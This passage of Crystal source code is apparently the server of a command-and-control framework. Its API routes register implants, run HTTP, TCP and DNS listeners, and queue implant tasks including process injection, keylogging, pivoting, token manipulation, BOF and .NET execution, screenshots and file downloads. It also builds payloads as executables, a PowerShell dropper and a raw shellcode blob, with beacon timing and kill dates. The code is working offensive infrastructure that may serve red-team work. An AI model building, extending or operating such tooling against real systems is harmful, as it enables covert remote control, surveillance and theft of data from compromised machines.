  # Validates `pivot` task args (docs/protocol.md "Pivoting"): port is a
  # required 1-65535 integer; bind is an optional address in the listener
  # host charset (the implant resolves it with inet_pton; absent means its
  # built-in default, 127.0.0.1). Checking at creation gives the operator an
  # immediate 400 instead of a dispatched-then-failed task. Args are stored
  # UNCHANGED. Returns an error message, or nil when valid.
  private def self.validate_pivot_args(args : JSON::Any) : String?
    h = args.as_h?
    return "args must be a JSON object" unless h

    port = h["port"]?
    n : Int32? = nil
    if port && port.raw.is_a?(Number)
      n = port.as_i?
    end
    return "pivot requires a 'port' (1-65535)" unless n && n >= 1 && n <= 65535

    if (v = h["bind"]?)
      s = v.as_s?
      return "pivot 'bind' must be a string" unless s
      unless s.matches?(/^[A-Za-z0-9._-]+$/)
        return "pivot 'bind' may only contain letters, digits, dot, dash, underscore"
      end
    end

    nil
  end

  # Validates `killproc` task args: pid is required and positive. Checking
  # at creation gives the operator an immediate 400 instead of a
  # dispatched-then-failed task. Returns an error message, or nil when
  # valid.
  private def self.validate_killproc_args(args : JSON::Any) : String?
    h = args.as_h?
    return "args must be a JSON object" unless h

    pid = h["pid"]?.try &.as_i?
    return "killproc requires a positive 'pid'" unless pid && pid > 0

    nil
  end

  # Dispatches the per-type arg validation (the validate_*_args helpers
  # above). Shared by the task POST route and the loop POST route: a
  # TimeLoop's inner task is validated exactly like a direct task, so
  # `timeloop 12 300 keylog` (missing action) fails with a 400 at
  # creation instead of every iteration failing on the implant. Types
  # without extra rules (shell, ps, ...) validate nothing here.
  private def self.validate_task_args(type : String, args : JSON::Any) : String?
    case type
    when "inject"
      # method/pid/source: the blob itself is resolved at dispatch time
      # (wire.cr task_record), args are stored unchanged.
      validate_inject_args(args)
    when "killproc"
      validate_killproc_args(args)
    when "keylog"
      # action/interval/max.
      validate_keylog_args(args)
    when "pivot"
      # port/bind.
      validate_pivot_args(args)
    when "bof"
      # exactly one of bof_id/data_b64, row exists, size cap; the object
      # bytes are resolved at dispatch time.
      validate_bof_args(args)
    when "dotnet"
      # mode required, exactly one of dotnet_id/data_b64, row exists; the
      # file bytes are resolved at dispatch time, no size cap (docs/
      # protocol.md "Dotnet").
      validate_dotnet_args(args)
    when "token"
      # action/pid/slot/label (docs/protocol.md "Token vault").
      validate_token_args(args)
    else
      nil
    end
  end

  # Announces a freshly created task on the event hub (task POST route and
  # the TimeLoop scheduler / loop POST route share it).
  private def self.broadcast_task_created(task : Task)
    hub.broadcast do |b|
      b.object do
        b.field "type", "task_created"
        b.field "task" { task.to_json(b) }
      end
    end
  end

  # TimeLoop caps (docs/protocol.md "TimeLoop"): a generous count —
  # enough for real repeated commands, small enough that a typo can't
  # queue millions of task rows — and a one-week max interval (anything
  # longer is a parked loop, not a repeated command).
  MAX_LOOP_COUNT        = 10_000_i64
  MAX_LOOP_INTERVAL_SEC = 7_i64 * 24 * 3600

  # ------------------------------------------------------------------ client

  private def self.register_client_routes
    get "/api/v1/health" do |env|
      json(env) do |b|
        b.object do
          b.field "status", "ok"
          b.field "version", VERSION
          b.field "ws_clients", hub.size.to_i64
        end
      end
    end

    get "/api/v1/agents" do |env|
      json(env) do |b|
        b.object do
          b.field "agents" do
            b.array do
              store.list_agents.each { |agent| agent.to_json(b) }
            end
          end
        end
      end
    end

    # No manual agent creation: agents appear when an implant first checks
    # in with a server-built payload (register_from_payload).

    get "/api/v1/agents/:id" do |env|
      id = env.params.url["id"]
      agent = store.agent(id)
      next error(env, 404, "agent not found") unless agent

      tasks = store.tasks_for_agent(id, limit: 20)
      json(env) do |b|
        b.object do
          b.field "agent" { agent.to_json(b, include_key: true) }
          b.field "recent_tasks" do
            b.array do
              tasks.each { |task| task.to_json(b) }
            end
          end
        end
      end
    end

    # Persistent per-agent session state (docs/protocol.md "Session state"):
    # the console transcript, the newest `ps` snapshot, every enum_dir
    # listing (oldest first — the client replays them in order so newer
    # data wins) and the working directory. The client fetches this the
    # first time it selects an implant, so a reload or a switch away and
    # back restores the working view instead of starting blank.
    get "/api/v1/agents/:id/session" do |env|
      id = env.params.url["id"]
      session = store.session(id)
      next error(env, 404, "agent not found") unless session
      json(env) { |b| session.to_json(b) }
    end

    patch "/api/v1/agents/:id" do |env|
      id = env.params.url["id"]
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body

      name = body["name"]?.try &.as_s?
      notes = body["notes"]?.try &.as_s?
      tags = body["tags"]?.try &.as_s?
      sleep_sec = body["sleep"]?.try &.as_i?.try &.to_i
      jitter_pct = body["jitter"]?.try &.as_i?.try &.to_i
      status = body["status"]?.try &.as_s?

      if status && !{"active", "killed"}.includes?(status)
        next error(env, 400, "status must be active or killed")
      end
      if sleep_sec && sleep_sec <= 0
        next error(env, 400, "sleep must be positive")
      end
      if jitter_pct && !(0..100).includes?(jitter_pct)
        next error(env, 400, "jitter must be 0-100")
      end

      agent = store.update_agent(id, name: name, notes: notes, tags: tags,
        sleep_sec: sleep_sec, jitter_pct: jitter_pct, status: status)
      next error(env, 404, "agent not found") unless agent

      hub.broadcast do |b|
        b.object do
          b.field "type", "agent_updated"
          b.field "agent" { agent.to_json(b) }
        end
      end
      json(env) do |b|
        b.object do
          b.field "agent" { agent.to_json(b, include_key: true) }
        end
      end
    end

    delete "/api/v1/agents/:id" do |env|
      id = env.params.url["id"]
      # Payload records outlive their agent (agent_id is SET NULL by the
      # foreign key) — the build history and artifacts stay downloadable.
      unless store.delete_agent(id)
        next error(env, 404, "agent not found")
      end
      hub.broadcast do |b|
        b.object do
          b.field "type", "agent_deleted"
          b.field "agent_id", id
        end
      end
      json(env) { |b| b.object { b.field "ok", true } }
    end

    get "/api/v1/agents/:id/tasks" do |env|
      id = env.params.url["id"]
      limit = query_int(env, "limit", 100)
      status = env.params.query["status"]?
      tasks = store.tasks_for_agent(id, limit: limit, status: status)
      json(env) do |b|
        b.object do
          b.field "tasks" do
            b.array do
              tasks.each { |task| task.to_json(b) }
            end
          end
        end
      end
    end

    post "/api/v1/agents/:id/tasks" do |env|
      id = env.params.url["id"]
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body

      type = body["type"]?.try &.as_s?
      if type.nil? || type.empty?
        next error(env, 400, "type is required")
      end
      unless TASK_TYPES.includes?(type)
        next error(env, 400, "unknown task type: #{type}")
      end
      args = body["args"]? || JSON::Any.new({} of String => JSON::Any)
      unless args.as_h?
        next error(env, 400, "args must be a JSON object")
      end
      # Validate the task's args now (per-type rules in
      # validate_task_args) so a bad task fails with a 400 instead of
      # being dispatched and failing on the implant. Args are stored
      # unchanged; blob sources are resolved at dispatch time (wire.cr
      # task_record).
      if (err = validate_task_args(type, args))
        next error(env, 400, err)
      end

      task = store.create_task(id, type, args)
      next error(env, 404, "agent not found") unless task

      broadcast_task_created(task)
      json(env, 201) do |b|
        b.object do
          b.field "task" { task.to_json(b) }
        end
      end
    end

    get "/api/v1/tasks" do |env|
      agent_id = env.params.query["agent_id"]?
      status = env.params.query["status"]?
      limit = query_int(env, "limit", 100)
      tasks = store.list_tasks(agent_id: agent_id, status: status, limit: limit)
      json(env) do |b|
        b.object do
          b.field "tasks" do
            b.array do
              tasks.each { |task| task.to_json(b) }
            end
          end
        end
      end
    end

    get "/api/v1/tasks/:id" do |env|
      id = env.params.url["id"].to_i64?
      task = id ? store.task(id) : nil
      next error(env, 404, "task not found") unless task

      result = store.result_for_task(task.id)
      json(env) do |b|
        b.object do
          b.field "task" { task.to_json(b) }
          if result
            b.field "result" { result.to_json(b) }
          else
            b.field("result") { b.null }
          end
        end
      end
    end

    # TimeLoops (docs/protocol.md "TimeLoop"): start a repeated command.
    # Body: {type, args?, count, interval_sec?} — the inner task is
    # validated exactly like a direct task (validate_task_args). The first
    # iteration is enqueued immediately (and broadcast like any REST-
    # created task); the scheduler fiber (loop_scheduler.cr) enqueues the
    # rest at the fixed interval_sec cadence. interval_sec 0 queues every
    # iteration at once (they then drain at the normal <=16-per-check-in
    # rate).
    post "/api/v1/agents/:id/loops" do |env|
      id = env.params.url["id"]
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body

      type = body["type"]?.try &.as_s?
      if type.nil? || type.empty?
        next error(env, 400, "type is required")
      end
      unless TASK_TYPES.includes?(type)
        next error(env, 400, "unknown task type: #{type}")
      end
      args = body["args"]? || JSON::Any.new({} of String => JSON::Any)
      unless args.as_h?
        next error(env, 400, "args must be a JSON object")
      end
      if (err = validate_task_args(type, args))
        next error(env, 400, err)
      end

      count = body["count"]?.try &.as_i?
      if count.nil? || count < 1
        next error(env, 400, "count is required (>= 1)")
      end
      if count > MAX_LOOP_COUNT
        next error(env, 400, "count too large (max #{MAX_LOOP_COUNT})")
      end
      interval = 0_i64
      if (v = body["interval_sec"]?)
        iv = v.as_i?
        next error(env, 400, "interval_sec must be an integer") unless iv
        interval = iv.to_i64
        if interval < 0 || interval > MAX_LOOP_INTERVAL_SEC
          next error(env, 400, "interval_sec must be between 0 and #{MAX_LOOP_INTERVAL_SEC}")
        end
      end

      loop_row = store.create_loop(id, type, args, count.to_i64, interval)
      next error(env, 404, "agent not found") unless loop_row

      # First iteration now, the rest on the scheduler's cadence. Re-read
      # the row afterwards so the response reflects the enqueued iteration.
      store.tick_loop(loop_row.id).each { |task| broadcast_task_created(task) }
      loop_row = store.loop_row(loop_row.id) || loop_row

      json(env, 201) do |b|
        b.object do
          b.field "loop" { loop_row.to_json(b) }
        end
      end
    end

    get "/api/v1/loops" do |env|
      agent_id = env.params.query["agent_id"]?
      status = env.params.query["status"]?
      limit = query_int(env, "limit", 100)
      loops = store.list_loops(agent_id: agent_id, status: status, limit: limit)
      json(env) do |b|
        b.object do
          b.field "loops" do
            b.array do
              loops.each { |loop_row| loop_row.to_json(b) }
            end
          end
        end
      end
    end

    # Stops an active loop: no further iterations are enqueued. Iterations
    # already enqueued stay in the task queue and still run (they are
    # ordinary task rows by then).
    delete "/api/v1/loops/:id" do |env|
      id = env.params.url["id"].to_i64?
      loop_row = id ? store.stop_loop(id) : nil
      next error(env, 404, "loop not found") unless loop_row

      json(env) do |b|
        b.object do
          b.field "loop" { loop_row.to_json(b) }
        end
      end
    end

    # Screenshots gallery: every completed screenshot task for one agent,
    # newest first, with the capture (base64) inline. One request feeds the
    # client's Screenshots tab — no per-task fetches.
    get "/api/v1/screenshots" do |env|
      agent_id = env.params.query["agent_id"]?
      next error(env, 400, "agent_id is required") unless agent_id
      limit = query_int(env, "limit", 200)
      shots = store.list_screenshots(agent_id, limit)
      json(env) do |b|
        b.object do
          b.field "screenshots" do
            b.array do
              shots.each do |shot|
                b.object do
                  b.field "task_id", shot.task_id
                  b.field "agent_id", shot.agent_id
                  b.field "created_at", shot.created_at
                  b.field "completed_at", shot.completed_at
                  b.field "data_b64", shot.data_b64
                end
              end
            end
          end
        end
      end
    end

    # ------------------------------------------------------------- downloads

    # Files pulled from implants with the `download` task (docs/protocol.md
    # "Downloads"). The list carries metadata only — raw bytes are fetched
    # via /download and only ride the wire result (task_results.data_b64)
    # until the downloads row records them.

    get "/api/v1/downloads" do |env|
      agent_id = env.params.query["agent_id"]?
      next error(env, 400, "agent_id is required") unless agent_id
      limit = query_int(env, "limit", 200)
      json(env) do |b|
        b.object do
          b.field "downloads" do
            b.array do
              store.list_downloads(agent_id, limit).each { |download| download.to_json(b) }
            end
          end
        end
      end
    end

    get "/api/v1/downloads/:id" do |env|
      id = env.params.url["id"].to_i64?
      download = id ? store.download(id) : nil
      next error(env, 404, "download not found") unless download

      json(env) do |b|
        b.object do
          b.field "download" { download.to_json(b) }
        end
      end
    end

    # Streams the stored file. Auth accepts ?token= (see AuthHandler),
    # same fallback as the payload/bof download.
    get "/api/v1/downloads/:id/download" do |env|
      id = env.params.url["id"].to_i64?
      download = id ? store.download(id) : nil
      next error(env, 404, "download not found") unless download

      bytes = store.download_bytes(download.id)
      next error(env, 404, "download bytes not found") unless bytes

      # The stored filename is a remote-path basename (free-form); only
      # the Content-Disposition value needs the payload-name charset.
      filename = sanitize_payload_name(download.filename, "download-#{download.id}.bin")
      env.response.content_type = "application/octet-stream"
      env.response.headers["Content-Disposition"] =
        %{attachment; filename="#{filename}"}
      env.response.write(bytes)
    end

    # ------------------------------------------------------------- listeners

    get "/api/v1/listeners" do |env|
      json(env) do |b|
        b.object do
          b.field "listeners" do
            b.array do
              store.list_listeners.each { |listener| listener_json(b, listener) }
            end
          end
        end
      end
    end

    post "/api/v1/listeners" do |env|
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body

      name = body["name"]?.try &.as_s?
      if name.nil? || name.strip.empty?
        next error(env, 400, "name is required")
      end
      name = name.strip

      host = body["host"]?.try &.as_s?
      if host.nil? || host.strip.empty?
        next error(env, 400, "host is required")
      end
      host = host.strip
      unless host.matches?(/^[A-Za-z0-9._-]+$/)
        next error(env, 400, "host may only contain letters, digits, dot, dash, underscore")
      end

      port = body["port"]?.try &.as_i?.try &.to_i
      if port.nil? || port <= 0 || port > 65535
        next error(env, 400, "port must be 1-65535")
      end

      sleep_sec = body["sleep"]?.try &.as_i?.try &.to_i || 30
      next error(env, 400, "sleep must be positive") unless sleep_sec > 0

      jitter_pct = body["jitter"]?.try &.as_i?.try &.to_i || 20
      unless (0..100).includes?(jitter_pct)
        next error(env, 400, "jitter must be 0-100")
      end

      notes = body["notes"]?.try &.as_s? || ""

      kind = body["kind"]?.try &.as_s? || "http"
      unless {"http", "tcp", "dns"}.includes?(kind)
        next error(env, 400, "kind must be http, tcp or dns")
      end

      domain = body["domain"]?.try &.as_s?
      domain = domain.strip if domain
      domain = nil if domain.try &.empty?
      if domain && !domain.matches?(/^[A-Za-z0-9.-]+$/)
        next error(env, 400, "domain may only contain letters, digits, dot and dash")
      end
      if domain && domain.size > 127
        next error(env, 400, "domain too long (max 127 characters)")
      end
      if kind == "dns" && domain.nil?
        next error(env, 400, "dns listeners require a domain")
      end

      listener =
        begin
          store.create_listener(name, host, port, sleep_sec, jitter_pct, notes,
            kind: kind, domain: domain)
        rescue ex : SQLite3::Exception
          # Lost a name-uniqueness race against a concurrent create.
          next error(env, 409, "listener name already exists")
        end
      # Bind the socket now; failures are recorded, not fatal (the row stays
      # so the operator can fix the port and toggle the listener).
      listener_manager.sync(listener)
      hub.broadcast do |b|
        b.object do
          b.field "type", "listener_created"
          b.field "listener" { listener.to_json(b) }
        end
      end
      json(env, 201) do |b|
        b.object do
          b.field "listener" { listener_json(b, listener) }
        end
      end
    end

    get "/api/v1/listeners/:id" do |env|
      listener = store.listener(env.params.url["id"])
      next error(env, 404, "listener not found") unless listener

      json(env) do |b|
        b.object do
          b.field "listener" { listener_json(b, listener) }
        end
      end
    end

    patch "/api/v1/listeners/:id" do |env|
      id = env.params.url["id"]
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body

      old = store.listener(id)
      next error(env, 404, "listener not found") unless old

      name = body["name"]?.try &.as_s?
      name = name.strip if name
      if name.try &.empty?
        next error(env, 400, "name may not be empty")
      end

      host = body["host"]?.try &.as_s?
      host = host.strip if host
      if host.try &.empty?
        next error(env, 400, "host may not be empty")
      end
      if host && !host.matches?(/^[A-Za-z0-9._-]+$/)
        next error(env, 400, "host may only contain letters, digits, dot, dash, underscore")
      end

      port = body["port"]?.try &.as_i?.try &.to_i
      if port && (port <= 0 || port > 65535)
        next error(env, 400, "port must be 1-65535")
      end

      sleep_sec = body["sleep"]?.try &.as_i?.try &.to_i
      if sleep_sec && sleep_sec <= 0
        next error(env, 400, "sleep must be positive")
      end

      jitter_pct = body["jitter"]?.try &.as_i?.try &.to_i
      if jitter_pct && !(0..100).includes?(jitter_pct)
        next error(env, 400, "jitter must be 0-100")
      end

      enabled = body["enabled"]?.try &.as_bool?
      notes = body["notes"]?.try &.as_s?

      kind = body["kind"]?.try &.as_s?
      if kind && !{"http", "tcp", "dns"}.includes?(kind)
        next error(env, 400, "kind must be http, tcp or dns")
      end

      domain = body["domain"]?.try &.as_s?
      domain = domain.strip if domain
      if domain.try &.empty?
        next error(env, 400, "domain may not be empty")
      end
      if domain && !domain.matches?(/^[A-Za-z0-9.-]+$/)
        next error(env, 400, "domain may only contain letters, digits, dot and dash")
      end
      if domain && domain.size > 127
        next error(env, 400, "domain too long (max 127 characters)")
      end
      # Cross-field: the *effective* (post-update) listener must be valid —
      # a dns listener needs a domain, from this body or the stored row.
      if (kind || old.kind) == "dns" && (domain || old.domain).nil?
        next error(env, 400, "dns listeners require a domain")
      end

      updated =
        begin
          store.update_listener(id, name: name, host: host, port: port,
            sleep_sec: sleep_sec, jitter_pct: jitter_pct, enabled: enabled,
            notes: notes, kind: kind, domain: domain)
        rescue ex : SQLite3::Exception
          next error(env, 409, "listener name already exists")
        end
      next error(env, 404, "listener not found") unless updated

      # Reconcile the socket when the endpoint, transport or kill switch
      # moved (a kind/domain change rebinds: the UDP listener captures the
      # zone at bind time).
      if updated.host != old.host || updated.port != old.port ||
         updated.enabled != old.enabled || updated.kind != old.kind ||
         updated.domain != old.domain
        listener_manager.sync(updated)
      end

      hub.broadcast do |b|
        b.object do
          b.field "type", "listener_updated"
          b.field "listener" { updated.to_json(b) }
        end
      end
      json(env) do |b|
        b.object do
          b.field "listener" { listener_json(b, updated) }
        end
      end
    end

    delete "/api/v1/listeners/:id" do |env|
      id = env.params.url["id"]
      # Close the socket first; agent/payload attribution is nulled by the
      # rows' ON DELETE SET NULL foreign keys.
      listener_manager.stop(id)
      deleted = store.delete_listener(id)
      next error(env, 404, "listener not found") unless deleted

      hub.broadcast do |b|
        b.object do
          b.field "type", "listener_deleted"
          b.field "listener_id", id
        end
      end
      json(env) { |b| b.object { b.field "ok", true } }
    end

    # One-shot payload generation (the listener-first flow): queues the
    # build in a single call. NO agent is created — the binary bakes only
    # the listener endpoint, beacon timing and its own payload id, and the
    # agent record appears when an implant first checks in with that id
    # (see register_from_payload). Host/port are snapshotted from the
    # listener onto the payload row; sleep/jitter may be overridden per
    # build.
    post "/api/v1/listeners/:id/payloads" do |env|
      # Parse the body first: an unread request body makes the server close
      # the connection after the response, killing keep-alive for the client.
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body

      listener = store.listener(env.params.url["id"])
      next error(env, 404, "listener not found") unless listener
      next error(env, 409, "listener disabled") unless listener.enabled

      if config.implant_dir.empty?
        next error(env, 503,
          "payload builds disabled: set HALITE_IMPLANT_DIR (or --implant-dir) to the implant source tree")
      end
      unless File.directory?(config.implant_dir)
        next error(env, 400, "implant tree not found at #{config.implant_dir} (HALITE_IMPLANT_DIR)")
      end

      artifact = body["artifact"]?.try &.as_s? || "exe"
      next error(env, 400, "artifact must be exe, ps1 or bin") unless {"exe", "ps1", "bin"}.includes?(artifact)

      arch = body["arch"]?.try &.as_s? || "x64"
      next error(env, 400, "arch must be x64 or x86") unless {"x64", "x86"}.includes?(arch)
      # The PIC blob is hand-rolled x64 assembly assumptions (PEB walk,
      # export hashing); x86 lands with the same work if ever needed.
      next error(env, 400, "bin artifacts are x64-only") if artifact == "bin" && arch != "x64"

      sleep_sec = body["sleep"]?.try &.as_i?.try &.to_i || listener.sleep
      next error(env, 400, "sleep must be positive") unless sleep_sec > 0

      jitter_pct = body["jitter"]?.try &.as_i?.try &.to_i || listener.jitter
      unless (0..100).includes?(jitter_pct)
        next error(env, 400, "jitter must be 0-100")
      end

      payload_name = body["name"]?.try &.as_s?
      # Artifact and default filename extension coincide (exe/ps1/bin).
      default_name = "geode.#{artifact}"
      payload_name = payload_name ? sanitize_payload_name(payload_name, default_name) : default_name
      payload_name = payload_name ? sanitize_payload_name(payload_name, default_name) : default_name

      # Debug builds bake -DHALITE_DEBUG in: the implant logs a detail line
      # per protocol step to stderr. Off by default.
      debug = body["debug"]?.try &.as_bool? || false

      # Optional kill date (ISO YYYY-MM-DD, year 2000-2100): validated here
      # so a bad date is a 400 before anything persists. The builder converts
      # it to UTC-midnight epoch seconds and bakes -DHALITE_KILL_EPOCH into
      # the implant, which exits cleanly on/after it. Blank/absent = none.
      kill_date = body["kill_date"]?.try &.as_s?.try &.strip
      begin
        parse_kill_date(kill_date)
      rescue ex : ArgumentError
        next error(env, 400, ex.message.not_nil!)
      end
      kill_date = nil if kill_date == ""

      # The payload snapshots its listener's transport (and DNS zone) so
      # later listener edits do not rewrite build history.
      payload = store.create_payload(artifact, arch, listener.host, listener.port,
        sleep_sec, jitter_pct, payload_name, listener.id,
        transport: listener.kind, dns_domain: listener.domain, debug: debug,
        kill_date: kill_date)

      hub.broadcast do |b|
        b.object do
          b.field "type", "payload_created"
          b.field "payload" { payload.to_json(b) }
        end
      end

      builder.start(payload)
      json(env, 202) do |b|
        b.object do
          b.field "payload" { payload.to_json(b) }
        end
      end
    end

    # ------------------------------------------------------------- payloads

    get "/api/v1/payloads" do |env|
      agent_id = env.params.query["agent_id"]?
      limit = query_int(env, "limit", 100)
      json(env) do |b|
        b.object do
          b.field "payloads" do
            b.array do
              store.list_payloads(agent_id: agent_id, limit: limit).each { |payload| payload.to_json(b) }
            end
          end
        end
      end
    end

    get "/api/v1/payloads/:id" do |env|
      id = env.params.url["id"].to_i64?
      payload = id ? store.payload(id) : nil
      next error(env, 404, "payload not found") unless payload

      json(env) do |b|
        b.object do
          b.field "payload" { payload.to_json(b) }
        end
      end
    end

    # Streams the built artifact (exe, the ps1 dropper with the binary
    # base64-embedded, or the raw pic blob). Auth accepts ?token= (see
    # AuthHandler), so scripts can fetch it without a custom header client.
    get "/api/v1/payloads/:id/download" do |env|
      id = env.params.url["id"].to_i64?
      payload = id ? store.payload(id) : nil
      next error(env, 404, "payload not found") unless payload

      path = Builder.payload_file(payload.id, payload.artifact)
      unless File.file?(path)
        next error(env, 404, "payload file not found (status: #{payload.status})")
      end

      env.response.content_type = "application/octet-stream"
      env.response.headers["Content-Disposition"] =
        %{attachment; filename="#{payload.name}"}
      File.open(path) { |file| IO.copy(file, env.response) }
    end

    delete "/api/v1/payloads/:id" do |env|
      id = env.params.url["id"].to_i64?
      payload = id ? store.delete_payload(id) : nil
      next error(env, 404, "payload not found") unless payload

      builder.remove_files(payload.id)
      hub.broadcast do |b|
        b.object do
          b.field "type", "payload_deleted"
          b.field "payload_id", payload.id
        end
      end
      json(env) { |b| b.object { b.field "ok", true } }
    end

    # ---------------------------------------------------------------- bofs

    # Stored COFF object files (docs/protocol.md "BOFs"). The list carries
    # metadata only — raw bytes are fetched via /download and only ride
    # wire dispatch otherwise.

    get "/api/v1/bofs" do |env|
      json(env) do |b|
        b.object do
          b.field "bofs" do
            b.array do
              store.list_bofs.each { |bof| bof.to_json(b) }
            end
          end
        end
      end
    end

    post "/api/v1/bofs" do |env|
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body

      name = body["name"]?.try &.as_s?
      if name.nil?
        next error(env, 400, "name is required")
      end
      if (err = validate_bof_name(name))
        next error(env, 400, err)
      end
      name = name.strip

      b64 = body["data_b64"]?.try &.as_s?
      next error(env, 400, "data_b64 is required") if b64.nil?
      bytes =
        begin
          Base64.decode_string(b64).to_slice
        rescue Base64::Error | ArgumentError
          next error(env, 400, "data_b64 is not valid base64")
        end
      next error(env, 400, "object is empty") if bytes.empty?
      if bytes.bytesize.to_i64 > BOFS_MAX_BYTES
        next error(env, 400,
          "object too large (#{bytes.bytesize} > #{BOFS_MAX_BYTES})")
      end

      bof =
        begin
          store.create_bof(name, bytes)
        rescue ex : SQLite3::Exception
          # Lost a name-uniqueness race against a concurrent create (same
          # guard as webhooks: strict 409 on duplicate name — sha256
          # duplicates under a DIFFERENT name are allowed on purpose).
          next error(env, 409, "bof name already exists")
        end
      json(env, 201) do |b|
        b.object do
          b.field "bof" { bof.to_json(b) }
        end
      end
    end

    get "/api/v1/bofs/:id" do |env|
      id = env.params.url["id"].to_i64?
      bof = id ? store.bof(id) : nil
      next error(env, 404, "bof not found") unless bof

      json(env) do |b|
        b.object do
          b.field "bof" { bof.to_json(b) }
        end
      end
    end

    # Streams the stored object. Auth accepts ?token= (see AuthHandler),
    # same fallback as the payload download.
    get "/api/v1/bofs/:id/download" do |env|
      id = env.params.url["id"].to_i64?
      bof = id ? store.bof(id) : nil
      next error(env, 404, "bof not found") unless bof

      bytes = store.bof_bytes(bof.id)
      next error(env, 404, "bof bytes not found") unless bytes

      # The stored name is free-form (webhook precedent); only the
      # Content-Disposition value needs the payload-name charset.
      filename = sanitize_payload_name(bof.name, "bof-#{bof.id}.obj")
      env.response.content_type = "application/octet-stream"
      env.response.headers["Content-Disposition"] =
        %{attachment; filename="#{filename}"}
      env.response.write(bytes)
    end

    delete "/api/v1/bofs/:id" do |env|
      id = env.params.url["id"].to_i64?
      deleted = id ? store.delete_bof(id) : nil
      next error(env, 404, "bof not found") unless deleted
      json(env) { |b| b.object { b.field "ok", true } }
    end

    # ---------------------------------------------------------------- dotnets

    # Stored .NET executables (docs/protocol.md "Dotnet"). Same surface as
    # the bofs endpoints minus the 1 MiB cap; the list carries metadata
    # only — raw bytes are fetched via /download and only ride wire
    # dispatch otherwise.

    get "/api/v1/dotnets" do |env|
      json(env) do |b|
        b.object do
          b.field "dotnets" do
            b.array do
              store.list_dotnets.each { |dotnet| dotnet.to_json(b) }
            end
          end
        end
      end
    end

    post "/api/v1/dotnets" do |env|
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body

      name = body["name"]?.try &.as_s?
      if name.nil?
        next error(env, 400, "name is required")
      end
      if (err = validate_dotnet_name(name))
        next error(env, 400, err)
      end
      name = name.strip

      b64 = body["data_b64"]?.try &.as_s?
      next error(env, 400, "data_b64 is required") if b64.nil?
      bytes =
        begin
          Base64.decode_string(b64).to_slice
        rescue Base64::Error | ArgumentError
          next error(env, 400, "data_b64 is not valid base64")
        end
      next error(env, 400, "file is empty") if bytes.empty?

      dotnet =
        begin
          store.create_dotnet(name, bytes)
        rescue ex : SQLite3::Exception
          # Lost a name-uniqueness race against a concurrent create (same
          # guard as bofs/webhooks: strict 409 on duplicate name).
          next error(env, 409, "dotnet name already exists")
        end
      json(env, 201) do |b|
        b.object do
          b.field "dotnet" { dotnet.to_json(b) }
        end
      end
    end

    get "/api/v1/dotnets/:id" do |env|
      id = env.params.url["id"].to_i64?
      dotnet = id ? store.dotnet(id) : nil
      next error(env, 404, "dotnet not found") unless dotnet

      json(env) do |b|
        b.object do
          b.field "dotnet" { dotnet.to_json(b) }
        end
      end
    end

    # Streams the stored file. Auth accepts ?token= (see AuthHandler),
    # same fallback as the payload/bof download.
    get "/api/v1/dotnets/:id/download" do |env|
      id = env.params.url["id"].to_i64?
      dotnet = id ? store.dotnet(id) : nil
      next error(env, 404, "dotnet not found") unless dotnet

      bytes = store.dotnet_bytes(dotnet.id)
      next error(env, 404, "dotnet bytes not found") unless bytes

      # The stored name is free-form (webhook precedent); only the
      # Content-Disposition value needs the payload-name charset.
      filename = sanitize_payload_name(dotnet.name, "dotnet-#{dotnet.id}.exe")
      env.response.content_type = "application/octet-stream"
      env.response.headers["Content-Disposition"] =
        %{attachment; filename="#{filename}"}
      env.response.write(bytes)
    end

    delete "/api/v1/dotnets/:id" do |env|
      id = env.params.url["id"].to_i64?
      deleted = id ? store.delete_dotnet(id) : nil
      next error(env, 404, "dotnet not found") unless deleted
      json(env) { |b| b.object { b.field "ok", true } }
    end

    get "/api/v1/events" do |env|
      agent_id = env.params.query["agent_id"]?
      limit = query_int(env, "limit", 100)
      events = store.list_events(agent_id: agent_id, limit: limit)
      json(env) do |b|
        b.object do
          b.field "events" do
            b.array do
              events.each { |event| event.to_json(b) }
            end
          end
        end
      end
    end

    # ------------------------------------------------------------ auth/users

    # Public (see AuthHandler): exchanges username/password for the
    # account's API key. The key then authenticates every other /api/v1
    # call (Bearer header or ?token= query fallback).
    post "/api/v1/auth/login" do |env|
      body = parse_json_body(env)
      unless body
        next error(env, 400, "invalid JSON body")
      end
      username = body["username"]?.try &.as_s?
      password = body["password"]?.try &.as_s?
      if username && password
        if (user = settings.authenticate(username, password))
          # Server-side audit event: shown live in operator Event Logs.
          record_login_event("user_login", user.username, client_ip(env))
          json(env) do |b|
            b.object do
              b.field "username", user.username
              b.field "api_key", user.api_key
            end
          end
        else
          record_login_event("user_login_failed", username, client_ip(env))
          error(env, 401, "invalid username or password")
        end
      else
        error(env, 400, "username and password are required")
      end
    end

    # Settings users-section management (operator-authenticated). The
    # create response is the only place a user's API key is ever exposed.
    get "/api/v1/settings/users" do |env|
      json(env) do |b|
        b.object do
          b.field "users" do
            b.array do
              settings.users.each { |u| u.to_json(b) }
            end
          end
        end
      end
    end

    post "/api/v1/settings/users" do |env|
      body = parse_json_body(env)
      unless body
        next error(env, 400, "invalid JSON body")
      end
      username = body["username"]?.try &.as_s?.try &.strip
      password = body["password"]?.try &.as_s?
      if username.nil? || username.empty? || password.nil? || password.empty?
        next error(env, 400, "username and password are required")
      end
      next error(env, 409, "user already exists") if settings.find_user(username)
      user = settings.add_user(username, password)
      json(env, 201) do |b|
        b.object do
          b.field "username", user.username
          b.field "api_key", user.api_key
        end
      end
    end

    delete "/api/v1/settings/users/:username" do |env|
      unless settings.remove_user(env.params.url["username"])
        next error(env, 404, "unknown user")
      end
      json(env) { |b| b.object { b.field "ok", true } }
    end

    # ------------------------------------------------------------- webhooks

    # Discord-style event POSTs (docs/protocol.md "Webhooks"). The webhooks
    # table is managed here and (as the authoritative source) by the
    # config file's webhooks: section; delivery itself runs on the
    # WebhookDispatcher fiber, never on these request paths.

    get "/api/v1/settings/webhooks" do |env|
      json(env) do |b|
        b.object do
          b.field "webhooks" do
            b.array do
              store.list_webhooks.each { |hook| hook.to_json(b) }
            end
          end
        end
      end
    end

    post "/api/v1/settings/webhooks" do |env|
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body

